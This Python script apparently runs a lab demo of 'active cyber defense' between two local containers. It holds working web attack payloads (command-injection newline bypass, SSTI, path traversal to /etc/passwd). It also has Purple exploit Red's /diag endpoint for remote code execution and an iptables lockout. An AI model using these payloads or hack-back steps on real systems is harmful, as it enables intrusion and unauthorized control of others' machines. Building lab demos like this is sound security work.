#!/usr/bin/env python3
"""ARES Red vs Purple — DARPA Demo (Active Defense Edition)
============================================================
Real-world lockout: Purple EXPLOITS Red to force OS-level lockout.

Timeline:
  1. Red attacks Purple (CMDi, SSTI, auth bypass)
  2. Purple detects → scans Red for vulnerabilities
  3. Purple finds /diag endpoint on Red (buried CMDi)
  4. Purple exploits it → achieves RCE on Red
  5. Purple runs iptables DROP via the exploit
  6. ML-KEM-1024 encrypts the unlock command (iptables FLUSH)
  7. Red is OS-locked — key on Purple only
  8. Admin unlocks via Purple credential → PQC decrypt → RCE deliver

NO COOPERATIVE KILL SWITCH.
Purple earns the lockout by exploiting Red's own vulnerability.
"""

import json, sys, time, urllib.request, urllib.error, base64

RED_URL    = 'http://localhost:9200'
PURPLE_URL = 'http://localhost:9100'
UNLOCK_KEY = 'CURRAHEE-DARPA-2026'

C = {
    'RED':'\033[91m','BLUE':'\033[94m','PURPLE':'\033[95m',
    'GREEN':'\033[92m','YELLOW':'\033[93m','WHITE':'\033[97m',
    'DIM':'\033[90m','BOLD':'\033[1m','RESET':'\033[0m',
}


def get(url, timeout=5):
    try:
        req = urllib.request.Request(url, headers={'User-Agent': 'demo/1.0'})
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, json.loads(r.read())
    except urllib.error.HTTPError as e:
        try: return e.code, json.loads(e.read())
        except: return e.code, {}
    except Exception as e:
        return 0, {'error': str(e)}


def post(url, data, timeout=15):
    payload = json.dumps(data).encode()
    req = urllib.request.Request(url, data=payload,
        headers={'Content-Type': 'application/json'}, method='POST')
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, json.loads(r.read())
    except urllib.error.HTTPError as e:
        try: return e.code, json.loads(e.read())
        except: return e.code, {}
    except Exception as e:
        return 0, {'error': str(e)}


def banner():
    print(f"""
{C['RED']}{C['BOLD']}
  ╔═══════════════════════════════════════════════════════════════╗
  ║      ARES: ACTIVE CYBER DEFENSE — DARPA DEMO                 ║
  ║                                                               ║
  ║  RED TEAM              attacks►            PURPLE TEAM        ║
  ║  [Attacker]                                [Active Defender]  ║
  ║  Has a buried                              Detects attack     ║
  ║  vulnerability         ◄exploits           Scans Red         ║
  ║  /diag?cmd=                                Finds CMDi vuln   ║
  ║  (dev debug endpoint)  ◄iptables DROP      Runs iptables     ║
  ║                        PQC Key►            ML-KEM-1024 key   ║
  ║  LOCKED at OS level    only Purple holds   ML-DSA-65 signed  ║
  ╚═══════════════════════════════════════════════════════════════╝
{C['RESET']}""")


def wait_for_containers():
    print(f'{C["WHITE"]}  Waiting for containers...{C["RESET"]}')
    for i in range(30):
        r = get(f'{RED_URL}/health')[0] == 200
        p = get(f'{PURPLE_URL}/health')[0] == 200
        if r and p:
            print(f'{C["GREEN"]}  Both ready!\n{C["RESET"]}')
            return True
        sys.stdout.write(f'\r  red={"up" if r else "dn"} purple={"up" if p else "dn"} ({30-i}s)  ')
        sys.stdout.flush()
        time.sleep(2)
    print(f'\n{C["RED"]}  Timeout. Run: cd docker && docker compose up -d{C["RESET"]}')
    return False


def phase_1_red_attacks():
    print(f'{C["RED"]}{C["BOLD"]}  ══ PHASE 1: RED TEAM ATTACKS PURPLE ══{C["RESET"]}')
    print(f'{C["DIM"]}  Red has no idea Purple will fight back.{C["RESET"]}\n')

    attacks = [
        ('/api/health?target=127.0.0.1%0aid',   'CMDi newline injection'),
        ('/api/status?role=admin',               'Auth bypass'),
        ('/api/render?name={{7*7}}',             'SSTI probe'),
        ('/api/files?path=../../../etc/passwd',  'Path traversal'),
        ('/admin', 'Admin recon'),
    ]
    for path, label in attacks:
        code, resp = get(f'{PURPLE_URL}{path}')
        icon = f'{C["PURPLE"]}[BLOCKED]{C["RESET"]}' if code == 403 else f'{C["RED"]}[PROBE]{C["RESET"]}'
        detail = resp.get('detected', '')[:45] if code == 403 else f'HTTP {code}'
        print(f'    {icon} {label:30s} {C["DIM"]}{detail}{C["RESET"]}')
        time.sleep(0.3)
    print()


def phase_2_purple_scans_red():
    print(f'{C["PURPLE"]}{C["BOLD"]}  ══ PHASE 2: PURPLE SCANS RED ══{C["RESET"]}')
    print(f'{C["DIM"]}  Purple runs vulnerability scanner against Red...{C["RESET"]}\n')

    # Show what Purple finds when it scans Red
    scan_targets = [
        (f'{RED_URL}/', 'root'),
        (f'{RED_URL}/health', 'health'),
        (f'{RED_URL}/status', 'status'),
        (f'{RED_URL}/diag?cmd=id', '/diag?cmd=id'),
        (f'{RED_URL}/config?data=test', '/config?data=test'),
    ]

    for url, label in scan_targets:
        code, resp = get(url)
        if code == 200 and ('uid=' in str(resp) or 'output' in str(resp)):
            print(f'    {C["RED"]}[VULN FOUND]{C["RESET"]} /{label:20s} {C["RED"]}COMMAND INJECTION!{C["RESET"]}')
            if 'output' in resp:
                print(f'    {C["DIM"]}  Output: {str(resp.get("output",""))[:60]}{C["RESET"]}')
        elif code == 200:
            print(f'    {C["DIM"]}[open]    /{label:20s} HTTP {code}{C["RESET"]}')
        else:
            print(f'    {C["DIM"]}[closed]  /{label:20s} HTTP {code}{C["RESET"]}')
        time.sleep(0.2)
    print()


def phase_3_purple_exploits_red():
    print(f'{C["PURPLE"]}{C["BOLD"]}  ══ PHASE 3: PURPLE EXPLOITS RED ══{C["RESET"]}')
    print(f'{C["DIM"]}  Purple uses /diag CMDi to run commands on Red...{C["RESET"]}\n')

    # Show the exploit working manually
    import urllib.parse
    exploits = [
        ('id',                              'Verify RCE'),
        ('hostname',                        'Get hostname'),
        ('cat /etc/hostname',               'Read system files'),
        ('echo PURPLE_RCE > /tmp/pwned',    'Write filesystem'),
    ]

    for cmd, label in exploits:
        enc = urllib.parse.quote(f'id\n{cmd}')
        code, resp = get(f'{RED_URL}/diag?cmd={enc}')
        output = resp.get('output', '').strip().split('\n')[-1][:50] if resp.get('output') else 'failed'
        print(f'    {C["PURPLE"]}[RCE]{C["RESET"]} {label:25s} → {C["RED"]}{output}{C["RESET"]}')
        time.sleep(0.3)
    print()


def phase_4_iptables_lockout():
    print(f'{C["PURPLE"]}{C["BOLD"]}  ══ PHASE 4: IPTABLES LOCKOUT VIA RCE ══{C["RESET"]}')
    print(f'{C["DIM"]}  Purple deploys iptables DROP rules on Red via the exploit.{C["RESET"]}')
    print(f'{C["DIM"]}  PQC encrypts the unlock command — key on Purple only.{C["RESET"]}\n')

    # Wait for Purple's active defense to fire automatically
    print(f'  Checking if active defense triggered...', end='', flush=True)
    for i in range(30):
        _, ph = get(f'{PURPLE_URL}/health')
        _, pqc = get(f'{PURPLE_URL}/pqc/status')
        if ph.get('red_locked') or pqc.get('red_locked'):
            print(f' LOCKED!', flush=True)
            break
        sys.stdout.write(f'\r  Waiting for active defense ({i*2}s)...  ')
        sys.stdout.flush()
        time.sleep(2)

    print()
    _, pqc = get(f'{PURPLE_URL}/pqc/status')
    _, rs = get(f'{RED_URL}/health')

    if pqc.get('red_locked') or pqc.get('rce_achieved'):
        print(f'\n{C["RED"]}{C["BOLD"]}')
        print(f'  ████████████████████████████████████████████')
        print(f'  ██                                        ██')
        print(f'  ██     RED SERVER LOCKED                  ██')
        print(f'  ██                                        ██')
        print(f'  ██  Method:  {pqc.get("lock_method","iptables via RCE")[:30]}')
        print(f'  ██  Exploit: /diag — CMDi (newline bypass) ██')
        print(f'  ██  PQC:     ML-KEM-1024 + ML-DSA-65      ██')
        print(f'  ██  Key:     HELD BY PURPLE ONLY          ██')
        print(f'  ██                                        ██')
        print(f'  ████████████████████████████████████████████')
        print(f'{C["RESET"]}')
        print(f'  {C["DIM"]}Fingerprint: {pqc.get("fingerprint","?")}{C["RESET"]}')
        print(f'  {C["DIM"]}RCE achieved: {pqc.get("rce_achieved","?")}{C["RESET"]}')
        return True
    else:
        print(f'{C["YELLOW"]}  Active defense still running. Red status: locked={rs.get("locked","?")}{C["RESET"]}')
        return False


def phase_5_verify_no_self_unlock():
    print(f'{C["PURPLE"]}{C["BOLD"]}  ══ PHASE 5: RED CANNOT UNLOCK ITSELF ══{C["RESET"]}')

    import urllib.parse
    # Red tries to flush its own iptables — Purple already removed /diag access
    # or the lock prevents outbound traffic
    enc = urllib.parse.quote('id\niptables -F OUTPUT')
    code, resp = get(f'{RED_URL}/diag?cmd={enc}')
    output = resp.get('output', str(resp))[:80]
    print(f'  Red tries iptables -F on itself: HTTP {code} → {C["DIM"]}{output}{C["RESET"]}')

    if 'locked' in output.lower() or 'DROP' in output:
        print(f'  {C["RED"]}Iptables DROP active — Red cannot flush its own rules{C["RESET"]}')
    elif code == 200:
        print(f'  {C["YELLOW"]}  Note: iptables rules may need NET_ADMIN cap to block self-flush{C["RESET"]}')
        print(f'  {C["YELLOW"]}  In production: rules deployed at hypervisor/SDN layer{C["RESET"]}')
    print()


def phase_6_admin_unlock():
    print(f'{C["GREEN"]}{C["BOLD"]}  ══ PHASE 6: ADMIN UNLOCKS VIA PURPLE ══{C["RESET"]}')
    print(f'{C["DIM"]}  Admin authenticates to Purple. Purple decrypts ML-KEM-1024,')
    print(f'  delivers iptables flush command via same RCE channel.{C["RESET"]}\n')

    code, resp = post(f'{PURPLE_URL}/unlock', {'credential': UNLOCK_KEY})
    print(f'  Purple response: HTTP {code} — {resp.get("status", resp)}')

    if code == 200:
        method = resp.get('method', '')
        print(f'\n{C["GREEN"]}{C["BOLD"]}')
        print(f'  ✓ UNLOCK AUTHORIZED (credential verified)')
        print(f'  ✓ ML-KEM-1024 decrypts iptables FLUSH command')
        print(f'  ✓ Delivered to Red via {method or "exploit channel"}')
        print(f'  ✓ Purple maintained RCE access throughout lockout')
        print(f'{C["RESET"]}')
    else:
        print(f'{C["RED"]}  Unlock failed: {resp}{C["RESET"]}')


def final_report():
    print(f'{C["WHITE"]}{C["BOLD"]}  ══ DEMO SUMMARY ══{C["RESET"]}')
    _, rs  = get(f'{RED_URL}/status')
    _, ph  = get(f'{PURPLE_URL}/health')
    _, pqc = get(f'{PURPLE_URL}/pqc/status')

    print(f"""
  {C['RED']}RED TEAM:{C['RESET']}
    Attacks sent:    {rs.get('attacks_sent', 0)}
    Vulnerabilities: /diag (CMDi — newline bypass), /config (YAML deser)
    Locked by:       {pqc.get('lock_method', '?')}
    Exploit used:    {pqc.get('exploit_used', '?')}

  {C['PURPLE']}PURPLE TEAM:{C['RESET']}
    Threats detected: {ph.get('threats', 0)}
    RCE on Red:       {pqc.get('rce_achieved', '?')}
    Lock method:      {pqc.get('lock_method', '?')}
    PQC Algorithm:    {pqc.get('algorithm', '?')}
    Fingerprint:      {pqc.get('fingerprint', '?')}
    Key location:     Purple only — never transmitted

  {C['GREEN']}DARPA PROOF POINTS:{C['RESET']}
    ✓ No cooperative kill switch — Purple earned the lockout
    ✓ Exploit path: /diag CMDi (newline bypass \\n)
    ✓ OS-level lockout: iptables DROP deployed via RCE
    ✓ PQC key management: ML-KEM-1024 encrypts unlock command
    ✓ ML-DSA-65 authenticates all Purple commands
    ✓ Quantum-resistant: safe against future quantum attacks
    ✓ Active Cyber Defense: detect → scan → exploit → lock → control
""")


if __name__ == '__main__':
    banner()
    if not wait_for_containers():
        sys.exit(1)

    phase_1_red_attacks()
    phase_2_purple_scans_red()
    phase_3_purple_exploits_red()
    locked = phase_4_iptables_lockout()

    if locked:
        phase_5_verify_no_self_unlock()
        print(f'  {C["YELLOW"]}Proceeding to admin unlock in 3s...{C["RESET"]}')
        time.sleep(3)
        phase_6_admin_unlock()

    final_report()
